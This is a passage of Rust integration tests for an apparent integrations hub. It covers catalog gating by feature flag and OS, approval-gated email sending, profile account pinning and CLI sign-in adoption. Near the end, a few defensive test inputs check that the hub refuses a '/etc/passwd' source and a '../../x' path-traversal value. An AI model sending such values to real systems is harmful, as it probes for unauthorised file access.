    let mut w = World::open_with("integrations-proxy-thread-os-gate", &features, Runs::Laptop, |hub, plugins, _| {
        let to = plugins.join("integrations").join("apple-notes");
        std::fs::create_dir_all(&to).unwrap();
        std::fs::copy(self::plugins().join("integrations/apple-notes/pill-plugin.json"), to.join("pill-plugin.json")).unwrap();
        hub.stop();
        hub.start_again();
    })
    .await;
    let (box_id, box_key) = w.hub.pair("Box");
    let _linux = match StandIn::hello_os(&w.hub.address(), &box_id, &box_key, &features, "Ubuntu 24.04").await {
        Greeted::Welcomed(stand, _) => stand,
        Greeted::Refused(why) => panic!("not welcomed: {why}"),
    };
    {
        let client = &mut w.client;
        wait("the machine's system on its row", QUICK, || (client.get("row", json!({ "kind": "node", "id": box_id }))["row"]["os"] == "Ubuntu 24.04").then_some(()));
    }
    let studio = w.studio_id.clone();
    let notes = w.client.created("integration.connect", json!({ "integration_id": "apple-notes", "default_node": studio }));

    let refused = w.refused("integration_update", json!({ "connection": notes, "default_node": box_id })).await;
    assert!(refused.contains("Apple Notes runs on Macs only: Box is a Linux machine"), "{refused}");
    assert_eq!(w.client.get("row", json!({ "kind": "integration_connection", "id": notes }))["row"]["default_node_id"], studio.as_str(), "kept where it was");

    // A machine that says nothing of its system: let through to the ask.
    let laptop = w.laptop_id.clone();
    let call = w.call("integration_update", json!({ "connection": notes, "default_node": laptop })).await;
    let result = w.result(&call).await;
    assert_eq!(result.error, None, "{}", result.content);
}

/// itm_01MAH8FHDSXN8VZ3WCQF44M3PQ: with the whole built-in catalog, the ones
/// held back until their sign-in is ready are offered to no one: not in the
/// member's catalog, an agent's (a query for its own name, the setup
/// catalog) or a suggestion for its own job, and a connection is refused in
/// plain words by either of its ids, in any case. Those beside them are
/// (Figma, Figma Code Connect, Stripe Link), and so are the five offered
/// again on their vendors' hosted servers.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_built_in_held_back_is_offered_to_no_one_and_refused_a_connection() {
    let features = [INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE, INTEGRATION_PROFILES_V2_FEATURE];
    let mut w = World::open_with("integrations-proxy-held-back", &features, Runs::Laptop, |hub, plugins, _studio| {
        every_bundled(plugins);
        hub.stop();
        hub.start_again();
    })
    .await;
    let studio = w.studio_id.clone();
    let ids_in = |listed: &Value| -> Vec<String> { listed.as_array().unwrap_or_else(|| panic!("{listed}")).iter().map(|i| i["id"].as_str().unwrap().to_owned()).collect() };

    // The member's catalog, whole but for them; an agent's setup one counts
    // as many and finds none of them.
    let read = w.client.get("read", json!({ "name": "integration.catalog", "args": {} }));
    let shipped = Catalog::load(&plugins()).len();
    let ids = ids_in(&read["entries"]);
    assert_eq!(ids.len(), shipped - HIDDEN_BUILT_IN_INTEGRATIONS.len());
    assert!(!ids.iter().any(|id| withheld_on_stable(id)), "{ids:?}");
    assert!(["cloudflare", "figma", "figma-code-connect", "stripe-link", "github", "datadog", "neon", "posthog", "stripe", "todoist"].iter().all(|id| ids.iter().any(|i| i == id)), "{ids:?}");
    let setup = w.answered("integration_catalog", json!({ "setup": true })).await;
    assert_eq!(setup["total"], json!(ids.len()), "{setup}");
    assert!(!ids_in(&setup["entries"]).iter().any(|id| withheld_on_stable(id)), "{setup}");

    for id in HIDDEN_BUILT_IN_INTEGRATIONS {
        let setup = w.answered("integration_catalog", json!({ "setup": true, "query": id })).await;
        assert!(!ids_in(&setup["entries"]).iter().any(|i| is_hidden_built_in(i)), "{id}: {setup}");
        let listed = w.answered("integration_catalog", json!({ "query": id.replace('-', " ") })).await;
        assert!(!ids_in(&listed["integrations"]).iter().any(|i| is_hidden_built_in(i)), "{id}: {listed}");
        for said in [id.to_string(), format!("dev.pill.{id}"), id.to_uppercase()] {
            let why = refusal(w.client.cmd("integration.connect", json!({ "integration_id": said, "default_node": studio })).unwrap_err());
            assert!(why.contains(&format!("{said} is not offered yet")), "{said}: {why}");
        }
    }
    for task in ["search Linear issues", "run Postgres migrations on Supabase", "refund a customer payment and check subscription invoices", "triage the top crash errors in Sentry"] {
        let suggested = w.answered("integration_suggest", json!({ "task": task })).await;
        assert!(!ids_in(&suggested["suggestions"]).iter().any(|i| is_hidden_built_in(i)), "{task}: {suggested}");
    }
    assert!(w.client.get("rows", json!({ "kind": "integration_connection" })).as_array().is_some_and(Vec::is_empty), "nothing was connected");
    // One beside them still connects, and so does one offered again.
    w.client.done("integration.connect", json!({ "integration_id": "figma", "default_node": studio }));
    w.client.done("integration.connect", json!({ "integration_id": "stripe" }));
    let _ = (&w.hub, &w.laptop_id);
}

/// NI-W5: an approved email sent through the real run (`exec_claiming`).
/// Its machine away, the member's yes is never spent; there, exactly the
/// approved draft is sent it, once. A refusal before the program starts is
/// said not sent, and one that stopped it midway not confirmed.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn an_approved_email_spends_its_yes_only_on_a_machine_that_is_there() {
    let features = [INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE, INTEGRATION_EGRESS_USER_NETNS_FEATURE, INTEGRATION_PROFILES_V2_FEATURE, INTEGRATION_RUNTIME_V3_FEATURE, INTEGRATION_EXEC_HELPERS_FEATURE, INTEGRATION_EGRESS_PORTS_FEATURE, INTEGRATION_EXEC_STDIN_FEATURE];
    let mut w = World::open_with("integrations-proxy-outward", &features, Runs::Laptop, |hub, plugins, _| {
        let to = plugins.join("integrations").join("emails");
        std::fs::create_dir_all(&to).unwrap();
        std::fs::copy(self::plugins().join("integrations/emails/pill-plugin.json"), to.join("pill-plugin.json")).unwrap();
        hub.set_env("PILL_HUB_FEATURES", "outward_email_cal_drafts");
        hub.stop();
        hub.start_again();
    })
    .await;
    let studio = w.studio_id.clone();
    // Kept at first by a machine that is paired and never on its line.
    let (attic, _) = w.hub.pair("the attic");
    let connection = w.client.created("integration.connect", json!({ "integration_id": "emails", "default_node": attic }));
    let profile = w.client.created("integration.profile_add", json!({ "integration_id": "emails", "name": "Work", "slug": "work", "provider": "gmail", "fields": { "email": "ops@pill.dev" }, "capability_tier": "standard" }));
    w.hub.signed_in(&profile);
    w.grant("emails", "standard");
    let approve = |w: &mut World, label: &str| -> String {
        let part = json!({ "kind": "outward_draft", "to": ["alex@supplier.example"], "subject": "Terms", "body": "Accepted.", "from_label": label, "integration_id": "emails" });
        let raised = w.client.done("ask.raise", json!({ "thread": w.thread, "title": "Send the terms?", "context": "The supplier asked for our terms today; approving sends this email as you.", "blocking": false, "parts": [part] }));
        let ask = raised.pointer("/output/ask/id").and_then(Value::as_str).unwrap_or_else(|| panic!("{raised}")).to_owned();
        w.client.done("ask.answer", json!({ "ask": ask, "part": "p1", "value": { "kind": "yes" }, "through": "web" }));
        ask
    };
    let summary = |w: &mut World, ask: &str| -> (bool, String, String) {
        let row = |w: &mut World, kind: &str, id: &str| w.client.get("rows", json!({ "kind": kind })).as_array().unwrap().iter().find(|r| r["row"]["id"] == id).unwrap_or_else(|| panic!("no {kind} {id}"))["row"].clone();
        let ask = row(w, "ask", ask);
        let part = &ask["parts"][0];
        let action = row(w, "outward_action", part["spec"]["outward_action_id"].as_str().unwrap());
        (!part["answer"]["used"].is_null(), action["status"].as_str().unwrap().to_owned(), action["summary"].as_str().unwrap().to_owned())
    };
    let tool = pill_hub::integrations::outward_email_cal::OUTWARD_SEND_TOOL;

    // Its machine away (a Mac asleep): nothing is spent, and it goes once
    // another keeps it.
    let ask = approve(&mut w, "Pill Ops <ops@pill.dev>");
    let away = w.refused(tool, json!({ "ask": ask, "part": "p1" })).await;
    assert!(away.contains("the attic") && away.contains("still good"), "{away}");
    let (used, status, _) = summary(&mut w, &ask);
    assert!(!used && status == "open", "{status}");
    w.client.done("integration.update", json!({ "connection": connection, "default_node": studio }));
    // Moved, its sign-in is not checked there yet: once it is, it sends.
    let unchecked = w.refused(tool, json!({ "ask": ask, "part": "p1" })).await;
    assert!(unchecked.contains("still good"), "{unchecked}");
    assert!(!summary(&mut w, &ask).0);
    w.hub.signed_in(&profile);

    // Shown as from another address than the profile sends as.
    for label in ["Pill <sales@pill.dev>", "Ops - other@pill.dev", "other@pill.dev (Pill)"] {
        let other = approve(&mut w, label);
        assert!(w.refused(tool, json!({ "ask": other, "part": "p1" })).await.contains("ask again with the right sender"), "{label}");
        assert!(!summary(&mut w, &other).0);
    }

    // Sent: the message on its standard input, once.
    let call = w.call(tool, json!({ "ask": ask, "part": "p1" })).await;
    let order = w.studio_runs_for(&call, "sent\n").await;
    let IntegrationOp::Exec { run, stdin, .. } = &order.op else { panic!("{:?}", order.op) };
    assert_eq!(run.argv, words(&["message", "send"]));
    assert!(stdin.as_deref().is_some_and(|m| m.starts_with("From: \"Pill Ops\" <ops@pill.dev>\r\nTo: alex@supplier.example\r\n")), "{stdin:?}");
    assert_eq!(w.result(&call).await.error, None);
    assert_eq!((summary(&mut w, &ask).0, summary(&mut w, &ask).1.as_str()), (true, "resolved"));
    assert!(w.refused(tool, json!({ "ask": ask, "part": "p1" })).await.contains("used already"));
    // A direct send is refused before any machine is asked.
    assert!(w.refused(EXEC_TOOL, json!({ "integration": "emails", "args": ["message", "add", "--send"] })).await.contains("outward_draft"));

    // Refused by the machine: not sent, unless it had started. One that
    // restarts or stops never began it, whatever it stops for.
    use pill_proto::integrations_exec::{restarting_reason, stopping_reason};
    let (restarting, stopping, slow) = (restarting_reason("0.2.0"), stopping_reason("told by a signal"), stopping_reason("its hub timed out after 90s"));
    for (reason, said) in [(restarting.as_str(), "Not sent: "), (stopping.as_str(), "Not sent: "), (slow.as_str(), "Not sent: "), ("himalaya could not start: no such file", "Not sent: "), ("himalaya timed out after 90s", "Not confirmed: "), ("himalaya's `stdin` could not be written: broken pipe", "Not confirmed: ")] {
        let ask = approve(&mut w, "Pill Ops <ops@pill.dev>");
        let call = w.call(tool, json!({ "ask": ask, "part": "p1" })).await;
        w.studio_answers(IntegrationResult::Refused { reason: reason.into() }).await;
        let told = w.result(&call).await.error.expect("not sent as far as is known");
        assert!(told.starts_with(&said.to_lowercase()), "{told}");
        let (used, status, line) = summary(&mut w, &ask);
        assert!(used && status == "cancelled" && line.starts_with(said), "{status} {line}");
    }
}

/// Calendar & Contacts is offered by a hub that says `integration_vdirsyncer`,
/// as a Stable one told nothing does, and by no other, whatever it says of the
/// hosting CLIs: elsewhere in neither catalog, never suggested, and refused a
/// connection by either id; there listed, suggested and connected as any
/// other.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn calendar_and_contacts_is_offered_only_by_a_hub_that_says_so() {
    let features = [INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE, INTEGRATION_PROFILES_V2_FEATURE];
    let ids_in = |listed: &Value| -> Vec<String> { listed.as_array().unwrap_or_else(|| panic!("{listed}")).iter().map(|i| i["id"].as_str().unwrap().to_owned()).collect() };
    let has = |listed: &Value, id: &str| ids_in(listed).iter().any(|i| i == id);
    for (name, told, clis, offered) in
        [("stable", None, true, true), ("neither", Some("-integration_dev_clis_native_login,-integration_vdirsyncer"), false, false), ("own", Some("-integration_dev_clis_native_login"), false, true), ("clis", Some("-integration_vdirsyncer"), true, false)]
    {
        let mut w = World::open_with(&format!("integrations-proxy-calendar-{name}"), &features, Runs::Laptop, |hub, plugins, _studio| {
            every_bundled(plugins);
            hub.stop();
            hub.set_env("PILL_APP_VERSION", "1.0.0");
            if let Some(told) = told {
                hub.set_env("PILL_FEATURES", told);
            }
            hub.start_again();
        })
        .await;
        let studio = w.studio_id.clone();
        let read = w.client.get("read", json!({ "name": "integration.catalog", "args": {} }));
        assert_eq!((has(&read["entries"], "vdirsyncer"), has(&read["entries"], "flyctl"), has(&read["entries"], "vercel")), (offered, clis, true), "{name}");
        let setup = w.answered("integration_catalog", json!({ "setup": true })).await;
        assert_eq!(setup["total"], json!(ids_in(&read["entries"]).len()), "{name}: {setup}");
        let setup = w.answered("integration_catalog", json!({ "setup": true, "query": "vdirsyncer" })).await;
        assert_eq!(has(&setup["entries"], "vdirsyncer"), offered, "{name}: {setup}");
        let listed = w.answered("integration_catalog", json!({ "query": "vdirsyncer" })).await;
        assert_eq!(has(&listed["integrations"], "vdirsyncer"), offered, "{name}: {listed}");
        let suggested = w.answered("integration_suggest", json!({ "task": "sync my calendar events and contacts" })).await;
        assert_eq!(has(&suggested["suggestions"], "vdirsyncer"), offered, "{name}: {suggested}");
        for said in ["VDIRSYNCER", "dev.pill.vdirsyncer", "vdirsyncer"] {
            if offered {
                continue;
            }
            let why = refusal(w.client.cmd("integration.connect", json!({ "integration_id": said, "default_node": studio })).unwrap_err());
            assert!(why.contains(&format!("{said} is not offered yet")), "{name}: {said}: {why}");
        }
        if offered {
            w.client.done("integration.connect", json!({ "integration_id": "vdirsyncer", "default_node": studio }));
        }
        let connected = w.client.get("rows", json!({ "kind": "integration_connection" })).as_array().map_or(0, Vec::len);
        assert_eq!(connected, usize::from(offered), "{name}");
    }
}

/// `itm_01MAH8HM8XH85AXPADP0ZCZAZW`: Fly.io, Railway, Netlify, Heroku and
/// PlanetScale, signed in through the browser, are offered by a hub that
/// says `integration_dev_clis_native_login`, as a Stable one told nothing
/// does, and by no other: elsewhere in neither catalog, never suggested, and
/// refused a connection by either id; there listed, suggested and connected
/// as any other, its profile kept to the way it signs in.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn the_hosting_clis_are_offered_only_by_a_hub_that_says_so() {
    let features = [INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE, INTEGRATION_PROFILES_V2_FEATURE];
    const JOBS: [(&str, &str); 5] = [("flyctl", "deploy machines on fly.io"), ("heroku", "scale heroku dynos and check logs"), ("netlify", "netlify site deploy"), ("planetscale", "planetscale deploy request"), ("railway", "railway deploy logs")];
    let ids_in = |listed: &Value| -> Vec<String> { listed.as_array().unwrap_or_else(|| panic!("{listed}")).iter().map(|i| i["id"].as_str().unwrap().to_owned()).collect() };
    // Calendar & Contacts is staged by a feature of its own: offered or not, it says nothing of the five.
    for (name, told, offered) in [("stable", None, true), ("off", Some("-integration_dev_clis_native_login"), false), ("on", Some("none,integration_dev_clis_native_login"), true)] {
        let mut w = World::open_with(&format!("integrations-proxy-hosting-clis-{name}"), &features, Runs::Laptop, |hub, plugins, _studio| {
            every_bundled(plugins);
            hub.stop();
            hub.set_env("PILL_APP_VERSION", "1.0.0");
            if let Some(told) = told {
                hub.set_env("PILL_FEATURES", told);
            }
            hub.start_again();
        })
        .await;
        let studio = w.studio_id.clone();
        let read = w.client.get("read", json!({ "name": "integration.catalog", "args": {} }));
        let ids = ids_in(&read["entries"]);
        for (id, feature) in STAGED_BUILT_IN_INTEGRATIONS {
            let said = if *feature == DEV_CLIS_SIGN_IN { offered } else { name != "on" };
            assert_eq!(ids.iter().any(|i| i == id), said, "{name}: {id}");
        }
        assert!(ids.iter().any(|i| i == "vercel") && !ids.iter().any(|i| is_hidden_built_in(i)), "{name}: {ids:?}");
        // An agent's setup catalog counts as many, and gives one of them to a
        // query for its own id only where it is offered.
        let setup = w.answered("integration_catalog", json!({ "setup": true })).await;
        assert_eq!(setup["total"], json!(ids.len()), "{name}: {setup}");
        for (id, task) in JOBS {
            let setup = w.answered("integration_catalog", json!({ "setup": true, "query": id })).await;
            assert_eq!(ids_in(&setup["entries"]).iter().any(|i| i == id), offered, "{name}: {setup}");
            let listed = w.answered("integration_catalog", json!({ "query": id })).await;
            assert_eq!(ids_in(&listed["integrations"]).iter().any(|i| i == id), offered, "{name}: {listed}");
            let suggested = w.answered("integration_suggest", json!({ "task": task })).await;
            assert_eq!(ids_in(&suggested["suggestions"]).iter().any(|i| i == id), offered, "{name}: {suggested}");
            if offered {
                w.client.done("integration.connect", json!({ "integration_id": id, "default_node": studio }));
            } else {
                for said in [id.to_string(), format!("dev.pill.{id}"), id.to_uppercase()] {
                    let why = refusal(w.client.cmd("integration.connect", json!({ "integration_id": said, "default_node": studio })).unwrap_err());
                    assert!(why.contains(&format!("{said} is not offered yet")), "{name}: {said}: {why}");
                }
            }
        }
        let connected = w.client.get("rows", json!({ "kind": "integration_connection" })).as_array().map_or(0, Vec::len);
        assert_eq!(connected, if offered { JOBS.len() } else { 0 }, "{name}");
        if !offered {
            continue;
        }
        for id in ["flyctl", "railway", "netlify", "heroku"] {
            for (slug, from, to) in [("own", "browser", "api_token"), ("kept", "api_token", "browser")] {
                let profile = w.client.created("integration.profile_add", json!({ "integration_id": id, "name": slug, "slug": slug, "provider": from }));
                let why = refusal(w.client.cmd("integration.profile_update", json!({ "profile": profile, "provider": to })).unwrap_err());
                assert!(why.contains("add another profile for the other way"), "{id}, {from} to {to}: {why}");
                w.client.done("integration.profile_update", json!({ "profile": profile, "provider": from }));
            }
        }
    }
}

/// A profile whose folder is seeded (Calendar & Contacts) stays one
/// account's, through the command itself: another provider or account is
/// refused and nothing kept of it; the same values, a value it did not have
/// and its name are taken. Its shipped manifest, under an id of its own.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_seeded_profile_is_never_moved_to_another_account() {
    const CALENDAR: &str = "calendar-desk";
    let mut w = World::open_with("integrations-proxy-seeded", &[INTEGRATION_EXEC_FEATURE, INTEGRATION_PROFILES_V2_FEATURE], Runs::Laptop, |hub, root, _| {
        let to = root.join("integrations").join(CALENDAR);
        std::fs::create_dir_all(&to).unwrap();
        let mut manifest: Value = serde_json::from_str(&std::fs::read_to_string(plugins().join("integrations/vdirsyncer/pill-plugin.json")).unwrap()).unwrap();
        manifest["id"] = json!(format!("dev.pill.{CALENDAR}"));
        std::fs::write(to.join("pill-plugin.json"), manifest.to_string()).unwrap();
        hub.stop();
        hub.start_again();
    })
    .await;
    let studio = w.studio_id.clone();
    w.client.done("integration.connect", json!({ "integration_id": CALENDAR, "default_node": studio }));
    let mine = json!({ "caldav_url": "https://dav.example.com/c/", "username": "jane" });
    let home = w.client.created("integration.profile_add", json!({ "integration_id": CALENDAR, "name": "Home", "slug": "home", "provider": "custom", "fields": mine }));
    for (change, says) in [
        (json!({ "provider": "icloud", "fields": { "email": "me@icloud.com" } }), "Add a new profile to switch providers"),
        (json!({ "clear": ["provider", "fields"] }), "Add a new profile to switch providers"),
        (json!({ "clear": ["fields"] }), "Add a new profile to connect a different account"),
        (json!({ "fields": { "caldav_url": "https://dav.example.com/c/", "username": "sam" } }), "Add a new profile to connect a different account"),
    ] {
        let mut args = change.clone();
        args["profile"] = json!(home);
        let refused = w.client.cmd("integration.profile_update", args).unwrap_err().to_string();
        assert!(refused.contains(says), "{change}: {refused}");
    }
    w.client.done("integration.profile_update", json!({ "profile": home, "fields": mine }));
    w.client.done("integration.profile_update", json!({ "profile": home, "name": "House" }));
    w.client.done("integration.profile_update", json!({ "profile": home, "fields": { "caldav_url": "https://dav.example.com/c", "carddav_url": "https://dav.example.com/a/", "username": "jane" } }));
    let rows = w.client.get("rows", json!({ "kind": "integration_profile" }));
    let row = rows.as_array().unwrap().iter().map(|row| &row["row"]).find(|row| row["id"] == home.as_str()).unwrap_or_else(|| panic!("{rows}"));
    assert_eq!((row["provider"].as_str(), row["fields"]["username"].as_str(), row["fields"]["carddav_url"].as_str()), (Some("custom"), Some("jane"), Some("https://dav.example.com/a/")));
}

/// Wave 4B: a sign-in already on a machine is looked for and used only for
/// the owner, only where the hub offers it, only on a machine that says it
/// can, and only for the built-in it is; and a profile reads signed in only
/// on that machine's word that the live check passed with it.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_sign_in_already_on_a_machine_is_used_only_once_its_check_passes_there() {
    use pill_proto::integrations_exec::{LocalSigninDetail, LocalSigninFault, LocalSigninSource, INTEGRATION_LOCAL_SIGNIN_ADOPT_FEATURE};
    const NOW: &[&str] = &[INTEGRATION_EXEC_FEATURE, INTEGRATION_PROFILES_V2_FEATURE, INTEGRATION_RUNTIME_V3_FEATURE, INTEGRATION_LOCAL_SIGNIN_ADOPT_FEATURE];
    const BEFORE: &[&str] = &[INTEGRATION_EXEC_FEATURE, INTEGRATION_PROFILES_V2_FEATURE, INTEGRATION_RUNTIME_V3_FEATURE];
    let start = |name: &str, features: &str| {
        let scratch = Scratch::new(name);
        let root = scratch.dir.join("plugins");
        for id in ["aws", "github", "cloudflare", "tailscale", "dia", "planetscale", "flyctl", "gitlab"] {
            let to = root.join("integrations").join(id);
            std::fs::create_dir_all(&to).unwrap();
            std::fs::copy(shipped_manifest(id), to.join("pill-plugin.json")).unwrap();
        }
        let hub = HubProcess::start(&scratch.dir, &[("PILL_HUB_PLUGINS", root.to_str().unwrap()), ("PILL_HUB_CLIENTS", "127.0.0.1:0"), ("PILL_HUB_FEATURES", features)]);
        (scratch, hub)
    };
    async fn hello(hub: &HubProcess, id: &str, key: &str, features: &[&str]) -> StandIn {
        match StandIn::hello_os(&hub.address(), id, key, features, "macOS 27").await {
            Greeted::Welcomed(stand, _) => stand,
            Greeted::Refused(why) => panic!("not welcomed: {why}"),
        }
    }
    async fn next(stand: &mut StandIn, result: IntegrationResult) -> IntegrationOp {
        let order = tokio::time::timeout(QUICK, stand.until("the machine's order", order_of)).await.expect("the machine is asked");
        stand.send(&NodeFrame::IntegrationAnswer(IntegrationAnswer { id: order.id, result })).await;
        order.op
    }
    async fn quiet(stand: &mut StandIn, why: &str) {
        assert!(tokio::time::timeout(Duration::from_millis(400), stand.until("an order it was never sent", order_of)).await.is_err(), "{why}");
    }
    const DETECT: &str = "integration.local_signin_detect";
    const ADOPT: &str = "integration.profile_local_signin_adopt";
    const CANCEL: &str = "integration.profile_local_signin_cancel";

    // Not offered: refused, with no machine asked.
    let (_off, hub) = start("integrations-local-signin-off", "stable,-local_signin_adopt");
    let mut client = hub.client();
    let (id, key) = hub.pair("Studio");
    let mut studio = hello(&hub, &id, &key, NOW).await;
    for name in [DETECT, ADOPT, CANCEL] {
        let refused = client.cmd(name, json!({ "integration_id": "github", "node_id": id, "attempt": "press-0001" })).unwrap_err();
        assert!(refused.to_string().contains("not turned on"), "{refused}");
    }
    quiet(&mut studio, "a hub that does not offer it").await;
    drop(hub);

    // PlanetScale and Fly.io are offered by a part of their own.
    let (_on, hub) = start("integrations-local-signin", "local_signin_adopt,integration_dev_clis_native_login");
    let mut client = hub.client();
    let (id, key) = hub.pair("Studio");
    let (old_id, old_key) = hub.pair("Attic");
    let mut studio = hello(&hub, &id, &key, NOW).await;
    let mut old = hello(&hub, &old_id, &old_key, BEFORE).await;
    let send = |name: &'static str, args: Value| {
        let mut client = hub.client();
        tokio::task::spawn_blocking(move || client.cmd(name, args))
    };
    let caps = client.try_get("read", json!({ "name": "integration.catalog", "args": { "only": "node_capabilities" } })).unwrap()["node_capabilities"].clone();
    assert_eq!((&caps[&id]["local_signin_adopt"], &caps[&old_id]["local_signin_adopt"]), (&json!(true), &json!(false)));

    // Looked for: the hub names the source, and says back only what it holds
    // to be a name.
    let asked = send(DETECT, json!({ "integration_id": "aws", "node_id": id }));
    let op = next(&mut studio, IntegrationResult::LocalSigninDetected { found: true, account_hint: Some("/Users/jane/.aws/credentials".into()), detail: Some(LocalSigninDetail::Temporary) }).await;
    assert_eq!(op, IntegrationOp::LocalSigninDetect { integration_id: "aws".into(), source: LocalSigninSource::AwsLocalConfig });
    assert_eq!(asked.await.unwrap().unwrap()["output"], json!({ "kind": "integration_local_signin_detected", "found": true, "source_label": "AWS CLI", "provider_hint": "access_key", "detail": "temporary" }));
    let asked = send(DETECT, json!({ "integration_id": "github", "node_id": id, "source": "github_local_config" }));
    next(&mut studio, IntegrationResult::LocalSigninDetected { found: false, account_hint: Some("octocat".into()), detail: None }).await;
    assert_eq!(asked.await.unwrap().unwrap()["output"], json!({ "kind": "integration_local_signin_detected", "found": false }));
    for (args, why) in [
        (json!({ "integration_id": "gitlab", "node_id": id }), "no sign-in of its own"),
        (json!({ "integration_id": "github", "node_id": id, "source": "aws_local_config" }), "not GitHub's own"),
        (json!({ "integration_id": "github", "node_id": id, "source": "/etc/passwd" }), "not GitHub's own"),
        (json!({ "integration_id": "github" }), "node_id"),
        (json!({ "integration_id": "github", "node_id": old_id }), "Attic runs a pill.dev from before"),
    ] {
        let refused = client.cmd(DETECT, args.clone()).unwrap_err();
        assert!(refused.to_string().contains(why), "{args}: {refused}");
    }
    quiet(&mut old, "a machine from before").await;

    // Used for a new profile: planned with the way's own check, and signed in
    // only on the machine's word that it passed.
    let mut made = |integration: &str, name: &str, provider: Option<&str>| {
        if name == "Work" {
            client.done("integration.connect", json!({ "integration_id": integration, "default_node": id }));
        }
        let mut args = json!({ "integration_id": integration, "name": name, "slug": name.to_lowercase() });
        if let Some(provider) = provider {
            args["provider"] = json!(provider);
        }
        client.created("integration.profile_add", args)
    };
    let (cloudflare, aws, typed, planetscale, tailscale) = (made("cloudflare", "Work", Some("oauth")), made("aws", "Work", None), made("cloudflare", "Token", Some("api_token")), made("planetscale", "Work", None), made("tailscale", "Work", None));
    let row = |profile: &str| hub.client().get("row", json!({ "kind": "integration_profile", "id": profile }))["row"].clone();
    let state = |profile: &str| row(profile)["auth_state"].as_str().unwrap_or_default().to_owned();
    let account = |profile: &str| row(profile)["account_label"].as_str().unwrap_or_default().to_owned();
    assert_eq!(state(&cloudflare), "unchecked");
    let not = |fault: LocalSigninFault| IntegrationResult::LocalSigninAdopted { adopted: false, saved: Vec::new(), account_label: None, fault: Some(fault) };
    let asked = send(ADOPT, json!({ "integration_id": "cloudflare", "profile_id": cloudflare }));
    let IntegrationOp::ProfileLocalSigninAdopt { run, source, expect_json, .. } = next(&mut studio, not(LocalSigninFault::Unreachable)).await else { panic!("an adoption") };
    assert_eq!((run.argv, run.profile.as_str(), source), (words(&["auth", "whoami", "--json"]), "work", LocalSigninSource::CloudflareLocalConfig));
    assert_eq!(expect_json, [("authenticated".to_owned(), json!(true)), ("tokenValid".to_owned(), json!(true))].into());
    let said = asked.await.unwrap().unwrap()["output"].clone();
    assert!(said["ok"] == false && said["error"].as_str().unwrap().starts_with("Pill couldn't reach"), "{said}");
    assert_eq!(state(&cloudflare), "unchecked", "nothing was found of it");
    let asked = send(ADOPT, json!({ "integration_id": "cloudflare", "profile_id": cloudflare }));
    next(&mut studio, not(LocalSigninFault::Rejected)).await;
    let said = asked.await.unwrap().unwrap()["output"].clone();
    assert_eq!(said["error"], "The Cloudflare CLI sign-in on Studio has expired or was revoked. Renew it there, or sign in below.");
    // The profile's own page has nothing "below".
    assert_eq!((state(&cloudflare).as_str(), row(&cloudflare)["auth_reason"].as_str()), ("expired", Some("The Cloudflare CLI sign-in on Studio has expired or was revoked.")));
    // A check that did not finish says nothing of the sign-in.
    let asked = send(ADOPT, json!({ "integration_id": "cloudflare", "profile_id": typed }));
    assert!(asked.await.unwrap().unwrap_err().to_string().contains("signs in another way"));
    let asked = send(ADOPT, json!({ "integration_id": "aws", "profile_id": aws }));
    next(&mut studio, not(LocalSigninFault::CheckFailed)).await;
    let said = asked.await.unwrap().unwrap()["output"].clone();
    assert!(said["error"].as_str().unwrap().starts_with("Pill couldn't check the AWS CLI sign-in on Studio."), "{said}");
    assert_eq!(state(&aws), "unchecked");
    let asked = send(ADOPT, json!({ "integration_id": "cloudflare", "profile_id": cloudflare }));
    next(&mut studio, IntegrationResult::LocalSigninAdopted { adopted: true, saved: vec!["SOMETHING_ELSE".into()], account_label: Some("jane.doe@mail.example.com".into()), fault: None }).await;
    assert_eq!(asked.await.unwrap().unwrap()["output"], json!({ "kind": "integration_local_signin_adopted", "ok": true, "saved_keys": [], "account_label": "jane.doe@mail.example.com" }));
    // Whose it is, kept by the hub as it is said good: no sheet writes it.
    assert_eq!((state(&cloudflare).as_str(), account(&cloudflare).as_str()), ("ok", "jane.doe@mail.example.com"));

    // Signed in again and canceled while its machine checks: the machine is
    // told which press, and the profile is left as it was, no check asked.
    let asked = send(ADOPT, json!({ "integration_id": "cloudflare", "profile_id": cloudflare, "attempt": "press-0001" }));
    let order = tokio::time::timeout(QUICK, studio.until("the adoption", order_of)).await.unwrap();
    assert!(matches!(&order.op, IntegrationOp::ProfileLocalSigninAdopt { attempt, .. } if attempt == "press-0001"), "{order:?}");
    let canceled = send(CANCEL, json!({ "integration_id": "cloudflare", "profile_id": cloudflare, "node_id": id, "attempt": "press-0001" }));
    let op = next(&mut studio, IntegrationResult::LocalSigninCancelled { stopped: true }).await;
    assert_eq!(op, IntegrationOp::ProfileLocalSigninCancel { integration_id: "cloudflare".into(), profile: "work".into(), attempt: "press-0001".into() });
    assert_eq!(canceled.await.unwrap().unwrap()["output"], json!({ "kind": "integration_local_signin_cancelled", "stopped": true }));
    studio.send(&NodeFrame::IntegrationAnswer(IntegrationAnswer { id: order.id, result: not(LocalSigninFault::Cancelled) })).await;
    assert_eq!(asked.await.unwrap().unwrap()["output"]["error"], "Sign-in was canceled before it finished.");
    quiet(&mut studio, "a canceled press asks for no check").await;
    assert_eq!((state(&cloudflare).as_str(), account(&cloudflare).as_str()), ("ok", "jane.doe@mail.example.com"));
    for (args, why) in [
        (json!({ "integration_id": "cloudflare", "profile_id": cloudflare }), "attempt"),
        (json!({ "integration_id": "cloudflare", "profile_id": cloudflare, "attempt": "../../x" }), "attempt"),
        (json!({ "integration_id": "cloudflare", "attempt": "press-0001" }), "profile_id"),
    ] {
        let refused = client.cmd(CANCEL, args.clone()).unwrap_err();
        assert!(refused.to_string().contains(why), "{args}: {refused}");
    }
    // One kept as another account's is that account's at once.
    let asked = send(ADOPT, json!({ "integration_id": "cloudflare", "profile_id": cloudflare }));
